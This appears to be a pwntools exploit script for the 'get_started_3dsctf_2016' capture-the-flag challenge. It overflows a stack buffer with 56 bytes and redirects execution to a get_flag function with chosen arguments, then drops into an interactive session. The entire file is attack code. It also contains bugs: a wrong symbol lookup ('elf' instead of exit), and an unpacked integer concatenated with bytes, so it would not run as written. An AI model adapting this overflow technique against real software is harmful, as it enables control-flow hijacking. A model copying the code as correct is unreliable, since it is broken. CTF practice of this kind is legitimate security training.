from pwn import *
context(log_level = 'debug')

file_ = r"E:\ctf\CTF2\PWN\get_started_3dsctf_2016\f5b5ad3d70129752edfdf90468f664ff0dc93f06c1e7c7ac1666ad2768ef1232"
q = process(file_)
elf = ELF(file_)

# get_flag	.text	080489A0	0000007A	0000000C	00000008	R	.	.	.	.	.	.	T	.	.
exit_ = elf.symbols["elf"]

payload = b'a' * 56 + p32(0x080489A0) + exit_ + p32(0x308cd64f) + p32(0x195719d1)

q.sendline(payload)
q.interactive()